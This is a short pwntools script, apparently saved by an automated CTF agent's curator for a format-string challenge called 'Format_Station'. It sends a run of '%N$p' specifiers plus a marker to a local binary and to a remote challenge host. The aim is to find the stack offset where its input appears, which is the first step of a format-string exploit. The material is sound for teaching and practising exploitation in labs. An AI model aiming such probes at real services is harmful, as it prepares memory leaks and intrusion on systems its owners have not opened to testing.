# Auto-curated by CHYing-agent ScriptCurator
# Origin challenge: pwn_Pwn_02.Format_Station_格式化空间站
# Source: poc_20260523_140334.py
# Language: python
# Score: 6
# Reasons: 脚本扩展名可执行; 包含可复用解题关键词: decode, extract, payload; 使用常见 CTF 编程/攻击库或接口; 包含可拆分复用的函数; 包含当前题目的目标地址，复用性降低
# Curated at: 2026-05-29T15:49:19+08:00
# Digest: 1db148d5f33b

from pwn import *
context.log_level='error'
elf=ELF('extracted_zip/format_station')

def test(payload, remote_target=False):
    if remote_target:
        io=remote('<TARGET_HOST>',33987,timeout=5)
    else:
        io=process('extracted_zip/format_station')
    io.recvuntil(b'Send your format beacon:',timeout=3)
    io.send(payload)
    try:
        out=io.recvuntil(b'Send your access packet:',timeout=3)
    except Exception as e:
        out=io.recvall(timeout=1)
    io.close()
    return out

# find stack index where appended marker is visible, local and remote
marker=0x4141414142424242
for remote_target in [False, True]:
    print('---', 'remote' if remote_target else 'local', '---')
    fmt=b''
    for i in range(10,31):
        fmt += f'%{i}$p.'.encode()
    payload=fmt + p64(marker) + b'\n'
    out=test(payload, remote_target)
    print(out.decode(errors='ignore'))
